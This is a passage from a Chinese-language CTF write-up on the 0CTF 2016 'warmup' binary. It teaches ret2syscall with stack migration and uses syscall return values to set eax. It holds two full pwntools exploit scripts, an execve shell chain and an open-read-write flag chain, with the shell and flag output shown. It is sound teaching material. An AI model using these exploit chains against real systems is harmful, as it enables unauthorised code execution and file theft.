`start` 不一样：它一进来就 `sub esp,0x10`，带着整个调用链往下挪 `0x10`。这样每一轮的缓冲区都错开 `0x10`，上一轮的 16 字节才能被保留在“新帧的上方”。

所以这不是“回哪里都行”，而是**只有带 `sub esp` 的入口才能做这种逐格迁移**。
{% endnote %}

{% note think **思考 08｜为什么链要倒着写？正着把第一块先发过去不行吗？** %}
不行，因为执行顺序和写入顺序是相反的。

栈往低地址长，每轮写入的位置比上一轮低 `0x10`。而 `ret` 是从**最低地址**那条返回地址开始执行的。也就是说，**最后写的那一轮，才是最先执行的那一轮**。

所以：

- 想最先执行的块 → 最后发；
- 想最后执行的块 → 最先发。

`reversed(range(4, len(exploit), 0x10))` 就是把 `exploit` 从尾巴往前切片，先发尾块，最后发头块。
{% endnote %}

## ADD_ESP：给 wrapper 擦屁股的 gadget

链的块结构还差最后一块拼图：`add esp,0x30; ret`。

![ROPgadget 找 add esp](image-10.png)

*图 10：`0x80481b8` 是干净的 `add esp,0x30; ret`*

```asm
 80481b8:       83 c4 30                add    $0x30,%esp
 80481bb:       c3                      ret
```

为什么需要它？想一想，我们调用 `SYS_READ`（`0x804811d`）之后，栈是什么样子：

```text
B+0x00:  SYS_READ        <- 从这里开始执行
B+0x04:  下一跳           <- SYS_READ 执行完 ret 到这里，此时 esp = B+0x08
B+0x08:  arg1 (fd)
B+0x0c:  arg2 (buf)
B+0x10:  arg3 (count)
B+0x14:  ...
```

`SYS_READ` 返回时，`esp` 指向 `B+0x04`，`ret` 把它弹掉，`esp` 变成 `B+0x08`。如果没有 `ADD_ESP`，下一个 gadget 会从哪里取参数？从 `B+0x0c`、`B+0x10`、`B+0x14` 取——正好把 `read` 的参数当成它自己的参数，链立刻跑偏。

所以需要一个“把参数跳过”的动作。`add esp,0x30; ret` 就是干这个的：

```text
SYS_READ 返回 -> ret 到 B+0x04 的 ADD_ESP，esp = B+0x08
ADD_ESP: add esp,0x30 -> esp = B+0x08 + 0x30 = B+0x38
         ret          -> 弹出 [B+0x38]，正好是下一块的开头
```

于是每一块的大小就定成了 `0x38`：

```text
[4 字节 call][4 字节 nxt][4 字节 arg1][4 字节 arg2][4 字节 arg3][0x24 字节填充]
```

填充为什么是 `0x24`？因为 `add esp,0x30` 从 `arg1` 的位置（`B+0x08`）开始跳，要跳到 `B+0x38`，中间得垫满：

```text
0x30 - 0x0c = 0x24
```

`0x0c` 是三个参数的总大小（`4 × 3`）。

![vuln 再放一次](image-9.png)

*图 11：`start` 开头的两次调用，每轮都会重新执行*

{% note think **思考 09｜`add esp,0x30` 里的 `0x30` 是随便选的吗？换成 `add esp,0x20` 行不行？** %}
不是随便选的，但也不是不可替换。

真正决定链结构的，是“跳过的字节数”。如果 gadget 是 `add esp,0x30`，那么从 `arg1` 开始跳 `0x30` 字节，下一块就在 `B+0x08+0x30 = B+0x38`，块大小 `0x38`，填充 `0x24`。

如果只有 `add esp,0x20`，那就跳 `0x20`，下一块在 `B+0x28`，块大小 `0x28`，填充 `0x14`。把 `block()` 里的 `filler` 跟着改掉，链一样能跑。

这题“刚好”只有一个 `add esp,0x30; ret`（`0x80481b8`），所以块大小就顺着它定了。注意 ROPgadget 还找出了 `0x80481b2` 和 `0x80481b3` 两个带 `add esp,0x30` 的 gadget，但它们前面多了 `fdivr` / `mov ebp,...`，会改寄存器甚至触发异常，别用；从 `0x80481b8` 进最干净。
{% endnote %}

## 拼出整条链（execve 版）

把前面的东西拼起来。

### gadget 清单

| 名字 | 地址 | 作用 | 备注 |
| --- | --- | --- | --- |
| `START` | `0x080480d8` | `sub esp,0x10` 然后重跑 | 栈迁移用 |
| `SYS_READ` | `0x0804811d` | `eax=3`，读参数，`int 0x80`，`ret` | 返回值 = 读到的字节数 |
| `SYS_WRITE` | `0x08048135` | `eax=4`，写参数，`int 0x80`，`ret` | 返回值 = 写出的字节数 |
| `SYSCALL` | `0x08048122` | 只搬参数，`int 0x80`，`ret` | **不改 `eax`** |
| `SYS_EXIT` | `0x0804814d` | `eax=1`，`ebx=0`，`int 0x80` | 兜底退出 |
| `ADD_ESP` | `0x080481b8` | `add esp,0x30; ret` | 跳过参数 |
| `BUF` | `0x08049000` | 自己选的可写地址 | 存 `/bin/sh` |

`BUF` 不是程序里的符号，是我们自己挑的一块可写内存。`0x08049000` 这题是可写的（老式静态二进制，数据页权限比较宽松），后面 ORW 能跑起来也证明了这一点。换环境的话，用 `readelf -S` 或 gdb 的 `info proc mappings` 确认一下最稳。

### 块结构和链

`block()` 函数就是按上面的格式拼一块：

```python
def block(call, a1, a2, a3, nxt=ADD_ESP, filler=0x24):
    return p32(call) + p32(nxt) + p32(a1) + p32(a2) + p32(a3) + b"A" * filler
```

两块就够：

```text
块 0：SYS_READ(0, BUF, 11)
      下一跳 = ADD_ESP
      -> 从标准输入（远程就是 socket）读 11 字节到 BUF，eax = 11

块 1：SYSCALL(BUF, 0, 0)
      下一跳 = SYS_EXIT
      -> ebx = BUF, ecx = 0, edx = 0, eax 还是 11
      -> int 0x80 = execve("/bin/sh", NULL, NULL)
```

为什么块 1 的下一跳是 `SYS_EXIT`？因为正常情况下 `execve` 会把整个进程替换掉，`int 0x80` 不会返回；但如果 `execve` 失败（比如路径不对），链会继续往下走，跳到 `SYS_EXIT` 干净地退出，而不是掉进一堆填充字节里崩掉。

`read` 读进来的 11 字节是 `"/bin/sh\x00AAA"`：

- 前 8 字节 `"/bin/sh\0"` 是路径；
- 后 3 字节 `"AAA"` 只是凑数，让 `read` 的返回值正好是 11。

`execve` 的第二个参数 `argv` 传 `NULL` 在 Linux 上是可以的，内核会把它当成空参数数组；第三个参数 `envp` 也传 `NULL`。

{% note think **思考 10｜为什么 `read` 一定要读 11 个字节？读 8 个不行吗？** %}
因为这条链把“`read` 的返回值”直接当成“下一个系统调用的编号”。

- 读 11 个字节 → `eax = 11` → `execve`；
- 读 8 个字节 → `eax = 8` → i386 的 8 号系统调用是 `creat`，链子就去做别的事了，拿不到 shell。

这不是巧合，是设计：**`read` 的长度参数，就是下一个系统调用的编号**。想让 `eax` 等于几，就让它读几个字节（前提是输入确实有那么多字节）。

同理，ORW 版本里 `write(1, BUF, 5)` 返回 5，正好把 `eax` 变成 `open` 的编号 5。这是在纯 syscall 题里非常常见的手法：**用上一个系统调用的返回值，喂给下一个系统调用当编号。**
{% endnote %}

{% note think **思考 11｜如果 `read` 没有读满 11 字节（比如只到了 5 字节），会发生什么？** %}
`eax` 就会等于实际读到的字节数，而不是 11。

假设只到了 5 字节：`eax = 5`，接下来 `SYSCALL` 会执行 `open(BUF, 0, 0)` 而不是 `execve`。`BUF` 里是半截 `"/bin/"`，`open` 失败返回负数，然后 `test eax,eax; js` 跳到 `SYS_EXIT`，程序直接退出，你只看到连接断开。

所以这条链对 `read` 的返回值**极其敏感**。发送 `"/bin/sh\0AAA"` 的 11 字节很小，正常情况下一次就到；如果偶发失败，先检查同步和网络，别急着改链。
{% endnote %}

## 写 exp

地址和思路都齐了，把 exp 写出来：

```python
from pwn import *

context(arch='i386', os='linux', log_level='info')

START     = 0x080480d8   # start 入口：sub esp,0x10
SYS_READ  = 0x0804811d   # mov eax,3; 搬参数; int 0x80; ret
SYS_WRITE = 0x08048135   # mov eax,4; ...
SYSCALL   = 0x08048122   # 只搬参数; int 0x80; ret（eax 不变）
ADD_ESP   = 0x080481b8   # add esp,0x30; ret
SYS_EXIT  = 0x0804814d   # mov eax,1; mov ebx,0; int 0x80
BUF       = 0x08049000   # 自己选的可写地址

HOST = '036cb519c4139fbda2835bae.tcp-ctf2.dasctf.com'
PORT = 9999

def block(call, a1, a2, a3, nxt=ADD_ESP, filler=0x24):
    return p32(call) + p32(nxt) + p32(a1) + p32(a2) + p32(a3) + b"A" * filler

# 块 0：read(0, BUF, 11) -> 读入 "/bin/sh\0AAA"，返回 11，eax = 11
# 块 1：SYSCALL(BUF, 0, 0) -> mov ebx=BUF; mov ecx=0; mov edx=0; int 0x80
#        此时 eax 还是 11，于是执行 execve(BUF, NULL, NULL)
exploit  = block(SYS_READ, 0, BUF, 11)
exploit += p32(SYSCALL) + p32(SYS_EXIT) + p32(BUF) + p32(0) + p32(0)

# io = process("./warmup")
io = remote(HOST, PORT, ssl=True, sni=HOST)

# 从链尾往链头写：第一次发的是最高地址（最后执行），最后一次发的是最低地址（最先执行）
for offset in reversed(range(4, len(exploit), 0x10)):
    io.recvuntil(b"Welcome to 0CTF 2016!\n")
    buf = b"A" * 0x20
    if offset == 4:
        # 最后一轮：不用再回 START，20 字节全是链
        buf += exploit[:offset + 0x10]
    else:
        # 中间轮：返回地址填 START，后面接 16 字节链
        buf += p32(START) + exploit[offset:offset + 0x10]
    buf += b"B" * (0x34 - len(buf))
    assert len(buf) == 0x34
    io.send(buf)

io.send(b"/bin/sh\x00AAA")   # 11 字节，前 8 字节是 "/bin/sh\0"
io.interactive()
```

### 逐段解释

**`block()`**：按 `[call][nxt][arg1][arg2][arg3][0x24 填充]` 拼一块，共 `0x38` 字节。下一跳默认是 `ADD_ESP`，这样 `call` 返回后能跳过参数，落到下一块开头。

**链的拼装**：块 0 是 `read`，块 1 是裸的 `SYSCALL`。注意块 1 不是用 `block()` 拼的，因为它的“下一跳”要放 `SYS_EXIT`，而且它是链的最后一块，不需要填充。

**`reversed(range(4, len(exploit), 0x10))`**：生成 `4, 0x14, 0x24, ...`，再倒过来。第一次循环拿到的 `offset` 最大，对应链尾；最后一次是 `4`，对应链头。

**`offset == 4` 分支**：最后一轮把 `exploit[:0x14]`（20 字节）原样写进去，前 4 字节自然就是链的第一个 gadget，不再需要 `START`。

**`buf += b"B" * (0x34 - len(buf))`**：保证每次正好发 52 字节，让每一轮的栈写入位置严格相差 `0x10`。多出来的 `B` 落在链外，不会被当作代码执行。

**两段发送**：链跑起来后的第一个动作是 `read(0, BUF, 11)`，所以 exp 要在发送完 5 轮之后补上 `"/bin/sh\x00AAA"`。

### 时间线

```text
每一轮：
程序：alarm(10); write("Welcome to 0CTF 2016!\n")   --> 你 recvuntil
程序：read(0, addr, 0x34)                            <-- 你 send(52 字节)
程序：write("Good Luck!\n")
程序：ret -> START（继续迁移）或链头（最后一轮）

最后一轮之后：
程序：链里的 read(0, BUF, 11)                         <-- 你 send("/bin/sh\0AAA")
程序：SYSCALL -> int 0x80 -> execve
```

`recvuntil(b"Welcome to 0CTF 2016!\n")` 是个天然的同步点：这句是 `start` 在 `vuln` 的 `read` 之前打印的。能收到它，说明上一轮的 `read` 已经返回、迁移已经完成，现在正停在下一轮的 `read` 前面。

![拿到 shell](image-11.png)

*图 12：`exp_shell.py` 拿到 shell，`ls` 后 `cat /flag`*

```text
$ ls
bin  boot  dev  etc  flag  home ...
$ cat /flag
CTF2{3a316961-2799-40b2-9070-2202546dd89e}
```

{% note think **思考 12｜为什么每一轮都要 `recvuntil`，不能把 5 轮数据一次性 `send` 完？** %}
乍一看可以：每次 `read` 上限是 `0x34`，我每轮也正好发 `0x34`，流水线发过去，第一次 `read` 吃 52 字节，第二次吃 52 字节，似乎没毛病。

问题在于：**`read` 不保证一次读满**。TCP 是字节流，`read` 只要缓冲区里有数据就会返回，可能只返回 40 字节，剩下的 12 字节被下一轮 `read` 吃掉。一旦读到的字节数不是 52，每一轮的栈写入位置就整体错位，链直接崩。

用程序自己的 `Welcome` 输出做同步，能保证“上一轮 `read` 已经结束、当前轮 `read` 即将开始”。这是 pwn 里的通用习惯：**能用 `recvuntil` 就别用 `sleep` 赌时序。**
{% endnote %}

{% note think **思考 13｜为什么最后要补 `B` 到 `0x34`？少发几个字节不行吗？** %}
补满是为了让每轮 `read` 消耗固定 52 字节，保证栈写入位置严格按 `0x10` 下移。

如果你少发几个字节，`read` 就会少读几个，下一轮的缓冲区位置虽然还是由 `sub esp,0x10` 决定，但上一轮只写了一部分的 16 字节区域会留下旧数据，链里就会出现空洞或错位。

补出来的 `B` 都在链的有效范围之外，链在执行到它们之前就已经 `execve` 成功或 `exit` 了，所以它们不会被当成代码。
{% endnote %}

## ORW 版：不 execve，也能读 flag

`execve` 版已经能拿 shell 了。但如果程序被 `seccomp` 禁掉了 `execve`，或者你想练“把多个系统调用串起来”，就得走 **ORW**：`open` → `read` → `write`，自己把文件内容读出来。

这题的 ORW 版和 `execve` 版是同一套骨架，只是链更长，正好用来说明“用返回值串系统调用”的威力。

```python
from pwn import *

context(arch='i386', os='linux', log_level='info')

START     = 0x080480d8   # 程序入口
SYS_READ  = 0x0804811d   # mov eax,3; mov ebx,[esp+4]; mov ecx,[esp+8]; mov edx,[esp+c]; int 0x80
SYS_WRITE = 0x08048135   # mov eax,4; ...
SYSCALL   = 0x08048122   # mov ebx,[esp+4]; mov ecx,[esp+8]; mov edx,[esp+c]; int 0x80（eax 不变）
ADD_ESP   = 0x080481b8   # add esp,0x30; ret
SYS_EXIT  = 0x0804814d
BUF       = 0x08049000   # RW 页
SYS_OPEN  = 5

HOST = '036cb519c4139fbda2835bae.tcp-ctf2.dasctf.com'
PORT = 9999

pathname = b"/flag\x00"

def block(call, a1, a2, a3, nxt=ADD_ESP, filler=0x24):
    return p32(call) + p32(nxt) + p32(a1) + p32(a2) + p32(a3) + b"A" * filler

# 一条 0x38 字节的块：[call][下一跳][arg1][arg2][arg3][0x24 填充]
# call 返回后 ret 到 [call+4]=ADD_ESP，add esp,0x30 正好跨过 args+filler 到下一块
exploit  = block(SYS_READ , 0, BUF, len(pathname))   # read(0, BUF, 6)  -> 读入路径
exploit += block(SYS_WRITE, 1, BUF, SYS_OPEN)        # write(1, BUF, 5) -> 返回 5，eax = 5
exploit += block(SYSCALL  , BUF, 0, 0)               # open(BUF, O_RDONLY, 0) -> fd = 3
exploit += block(SYS_READ , 3, BUF, 0x100)           # read(3, BUF, 0x100) -> 读 flag
exploit += p32(SYS_WRITE) + p32(SYS_EXIT) + p32(1) + p32(BUF) + p32(0x100)  # write(1, BUF, 0x100)

# io = process("./warmup")
io = remote(HOST, PORT, ssl=True, sni=HOST)

# 从链尾往前，每次回入口 START 重新触发一次 read，把 0x10 字节拼到上一块下方
for offset in reversed(range(4, len(exploit), 0x10)):
    io.recvuntil(b"Welcome to 0CTF 2016!\n")
    buf  = b"A" * 0x20
    if offset == 4:
        buf += exploit[:offset + 0x10]          # 最后一块：ret 直接进链头
    else:
        buf += p32(START) + exploit[offset:offset + 0x10]
    buf += b"B" * (0x34 - len(buf))
    assert len(buf) == 0x34
    io.send(buf)

io.send(pathname)                                # 给链里第一块的 read 消费
data = io.recvall(timeout=5)
print("RAW:", repr(data))
```

### 每一步的 eax 是怎么走的

| 块 | 调用 | 返回值 / 结果 |
| --- | --- | --- |
| 0 | `read(0, BUF, 6)` | 读入 `"/flag\0"`；`eax = 6`，但下一块会重设 `eax` |
| 1 | `write(1, BUF, 5)` | 打印 `"/flag"`；`eax = 5` → 正好是 `open` 的号 |
| 2 | `SYSCALL(BUF, 0, 0)` | `open(BUF, O_RDONLY, 0)`；返回 `fd = 3` |
| 3 | `read(3, BUF, 0x100)` | 把 flag 读进 `BUF`；`eax = 实际长度` |
| 4 | `write(1, BUF, 0x100)` | 打印 flag（后面跟一串 `\0`） |

几个设计点：

**块 1 为什么用 `write(1, BUF, 5)`，而不是 `write(1, BUF, 6)`？**
因为第三个参数在这里“一箭双雕”：它既是写出的字节数（5，正好是 `"/flag"`），又是 `write` 的返回值，进而成为下一个系统调用的编号。`SYS_OPEN = 5` 这个常量就是拿来当长度用的。如果写成 6，`eax` 就变成 6，下一个系统调用就变成 `close` 去了。

**块 2 为什么用裸的 `SYSCALL` 而不是 `SYS_*` wrapper？**
因为 `open` 的调用号 5 已经在 `eax` 里了，任何 `mov eax, 3/4` 的 wrapper 都会把它改掉。`0x8048122` 只搬参数、不碰 `eax`，正好。

**块 3 为什么从 `fd = 3` 读？**
`open` 返回的 fd 没有地方存（没有 `mov ebx, eax` 之类的 gadget），但 Linux 分配 fd 是“当前最小的可用值”。进程启动时 0/1/2 已经被占用，程序也没开别的文件，所以第一个 `open` 稳定返回 3。这是环境特性，不是语言保证。

**最后一块为什么写 `0x100` 字节，而不是 flag 的实际长度？**
因为 `read(3, ...)` 的返回值在 `eax` 里，要把它当 `write` 的长度，需要 `mov edx, eax` 之类的 gadget，这题没有。所以只能写一个足够大的固定长度，多打印的 `\0` 无害。

![ORW 的结果](image-12.png)

*图 13：先打印 `/flag`，后面跟着 flag 和一堆 `\0`*

输出里的 `RAW` 大致是：

```text
b'Good Luck!\n/flagCTF2{3a316961-2799-40b2-9070-2202546dd89e}\n\x00\x00...'
```

`Good Luck!` 是最后一轮 `vuln` 打印的，`/flag` 是块 1 打印的，后面就是 flag 和 `0x100` 长度多出来的零。

{% note think **思考 14｜`open` 返回的 fd 为什么可以直接写死成 3？如果环境变了还成立吗？** %}
成立的前提是：进程启动时 0/1/2 已经分别对应标准输入、标准输出、标准错误，而且程序在这之前没有打开过别的文件。Linux 的 `open` 返回“当前最小的可用 fd”，所以第一个 `open` 就是 3。

在远程环境里，0/1/2 通常都被服务框架 dup 成同一个 socket，fd 3 空着，所以能稳定拿到 3。

但这个假设不牢靠：如果程序之前 `open` 过日志、加载过配置，或者服务端用了额外的 fd，返回值就不是 3 了。稳妥的做法是用 `openat`、先 `close(0)` 腾出 fd，或者干脆泄漏 `open` 的返回值——只是这题没有那样的 gadget，所以只能依赖环境固定。

CTF 里“环境固定”是可以接受的近似；真实漏洞利用里，这种写死要格外小心。
{% endnote %}

## 知识点补充

### 1. 为什么这题不能用 ret2libc

| 技术 | 前提 | 这题为什么不行 |
| --- | --- | --- |
| ret2text | 程序里有后门 | 没有后门 |
| ret2shellcode | 栈或 RWX 页可执行 | NX 开着，栈不可执行 |
| ret2plt | 程序导入过目标函数 | 没有动态链接，没有 PLT |
| ret2libc | 有 libc，能泄漏地址 | **根本没有 libc** |
| ret2syscall | 有 `int 0x80` / `syscall` | 就是这题 |

`file` 说 statically linked，但前面已经解释过：它没有链 glibc，是纯手写汇编。所以 `system`、`execve` 这些符号都不存在，唯一的路就是自己摆寄存器、自己 `int 0x80`。

### 2. 用返回值控制寄存器：一个通用套路

| 系统调用 | 返回值 | 可以拿来当什么 |
| --- | --- | --- |
| `read` | 读到的字节数 | 任意系统调用号（读到几就是几） |
| `write` | 写出的字节数 | 任意系统调用号 |
| `open` | 文件描述符 | 后续 `read` / `write` 的第一个参数 |
| `brk` / `mmap` | 地址 | 后续读写的目标 |

这题用了前两条：

- `read(11)` → `eax = 11` → `execve`；
- `write(5)` → `eax = 5` → `open`。

在纯 syscall 题里，看到“没有 `pop eax`”别慌，先找找有没有 `read` / `write`：它们天然会往 `eax` 里写一个可控的数。

### 3. 栈迁移的两种思路

| 方式 | 代表指令 | 特点 |
| --- | --- | --- |
| 少量多次 | `ret` 回带 `sub esp,0x10` 的入口 | 每轮挪一小格，适合一次写不完的题 |
| 一次性大迁移 | `leave; ret`、`pop rsp`、`xchg esp, eax` | 直接把 `esp` 指到一块可控内存 |

这题是前者：没有能一次搬走栈的 gadget，只能靠 `start` 的 `sub esp,0x10` 一格格挪。后者在有大块可控内存（比如堆、`.bss`）时更常见。

### 4. alarm(10) 的两个影响

`start` 每轮都会执行 `alarm(10)`：

1. **每轮重设 10 秒**。如果某一轮交互太慢（比如在 gdb 里单步），进程会被 `SIGALRM` 杀掉。
2. **闹钟会跨 `execve` 保留**。拿到 shell 之后，原来那个 10 秒的定时器还在，所以别磨蹭，尽快 `cat /flag`。这也是为什么很多 pwn 题拿到 shell 后要马上读 flag，而不是先 `ls` 半天。

（在 Linux 上，`alarm()` 设置的定时器确实会跨 `execve` 保留；如果换系统或换实现，行为可能不同。）

### 5. 如果 NX 关了会怎样

如果这题 NX 关闭，栈可执行，那根本不用这么麻烦：直接把 shellcode 放 `addr`，覆盖返回地址为栈地址就行——就是上一题 ret2shellcode 的套路。

但 NX 开着，栈上的字节只能读不能执行，所以只能走 ROP / syscall。这也是为什么这题要绕这么大一圈。

## 几个容易踩的坑

| # | 坑 | 现象 | 正确做法 |
| --- | --- | --- | --- |
| 1 | 照抄 `pop eax; ret` 模板 | ROPgadget 找不到，链拼不出来 | 用 `read` / `write` 的返回值控 `eax` |
| 2 | 跳到 `0x804811d` 去 `execve` | `eax` 被改成 3，又变成 `read` | 跳到 `0x8048122`，跳过 `mov eax,3` |
| 3 | 想用 `vuln` 里那次 `read` 的返回值 | 被 `0xdeadbeaf` 覆盖 | 在链里再 `read` 一次 |
| 4 | `ret` 回 `vuln` 而不是 `start` | `add esp,0x30` 把栈清掉，数据互相覆盖 | 回 `start`，靠 `sub esp,0x10` 迁移 |
| 5 | 链正序发送 | 最先执行的是链尾，跳到错误地址 | `reversed` 倒序，先发链尾 |
| 6 | 忘了 `ADD_ESP` | 下一个 gadget 把参数当自己的，跳飞 | 每块后接 `add esp,0x30; ret` |
| 7 | `block()` 的 `filler` 算错 | 下一块错位 4/8 字节 | `filler = 0x30 - 0x0c = 0x24` |
| 8 | 最后一轮也填 `START` | 链头变成 `START`，重新开始死循环 | `offset == 4` 时直接写链 |
| 9 | 读的字节数不等于调用号 | `execve` 变成 `creat` 等别的 syscall | `/bin/sh\0AAA` 正好 11 字节 |
| 10 | 每轮不等 `Welcome` 就发 | 短读导致 52 字节错位 | `recvuntil` 同步 |
| 11 | 32 位程序用了 `p64` | 地址错位，`ret` 跳飞 | i386 一律 `p32` |
| 12 | `BUF` 选到只读页 | `read` 失败 → `js` → `exit` | 选可写地址，gdb 确认 |
| 13 | 从 `0x80481b2` / `0x80481b3` 进 `ADD_ESP` | 先执行 `fdivr` / `mov ebp`，可能崩 | 从干净的 `0x80481b8` 进 |
| 14 | 拿到 shell 后慢慢来 | `alarm(10)` 跨 `execve` 保留，超时被杀 | 尽快 `cat /flag` |

## 完整流程速查

| 步骤 | 目的 | 操作 | 结果 |
| --- | --- | --- | --- |
| 1 | 看类型 | `file warmup` | 32 位、静态、stripped |
| 2 | 看保护 | `checksec --file=warmup` | No RELRO / No canary / NX / No PIE |
| 3 | 看入口 | IDA 看 `start` | `alarm(10)`、`write(Welcome)`、`vuln`、`exit` |
| 4 | 认 wrapper | 看 `sub_804811d/135/14d` | `read` / `write` / `exit` 的系统调用包装器 |
| 5 | 找溢出 | `sub_804815A` | `addr[32]`，`read` 0x34，偏移 0x20 |
| 6 | 找 gadget | `ROPgadget` | 只有 `add esp,0x30; ret`，没有 `pop eax` |
| 7 | 定方案 | 用 `read` 返回值 | `read(0, BUF, 11)` → `eax = 11` |
| 8 | 栈迁移 | `ret` 回 `START` | 每轮 `sub esp,0x10`，链倒着写 |
| 9 | 拼链 | `block()` | `read` + `SYSCALL` + `exit` |
| 10 | 写 exp | `reversed` + `recvuntil` | 链尾先发，链头最后发 |
| 11 | 拿 shell | `send("/bin/sh\0AAA")` | `cat /flag` |
| 12 | ORW 变体 | `read` → `write` → `open` → `read` → `write` | 不依赖 `execve` 也能读 flag |

## 小结

这题看起来只是一道“ret2syscall 入门”，实际上把三个很通用的技巧串在了一起。拆开来看，就四件事：

1. **没有 `pop eax` 时，系统调用的返回值就是最好的 `set register`。** `read` 读几个字节，`eax` 就是几；`write` 写几个字节，`eax` 就是几。纯 syscall 题里，这是最常用的“造数”手段。
2. **wrapper 是双面人：外面 cdecl，里面 syscall ABI。** 它从栈上取参数，再把参数搬进寄存器。正因为如此，我们才能用 ROP 在栈上摆好参数去调它。
3. **栈迁移不是玄学。** `start` 的 `sub esp,0x10` 就是那个“往下挪一格”的工具；链要从尾往头写，因为最后写的那一轮地址最低、最先执行。
4. **`ADD_ESP` 是 cdecl 参数和 ROP 链之间的桥。** 没有它，`read` 的参数会被下一个 gadget 当成自己的参数，链立刻崩。

如果只记一句话：**没有 `pop` 就去找 `mov` 或者返回值；一次写不下就回入口，把栈一格格挪。**

最后留三个问题，你可以自己想一想：

1. 如果出题人把 `sub_804815A` 结尾的 `add esp,0x30` 去掉，栈迁移会变简单还是变难？还能怎么攒链？
2. 如果 `read` 的 wrapper 写成 `xor eax,eax; mov al,3`，我们的利用会受影响吗？为什么？
3. 如果程序开了 `seccomp`，只允许 `read` / `write` / `open`，ORW 链要怎么调整？如果连 `open` 也被禁，只剩 `openat`，又该怎么改？

下一步可以试试：带泄漏的 ret2libc、SROP（`sigreturn`）、`seccomp-tools` 看沙箱规则，或者把这题换成 64 位版本，用 `syscall` 重写一遍。
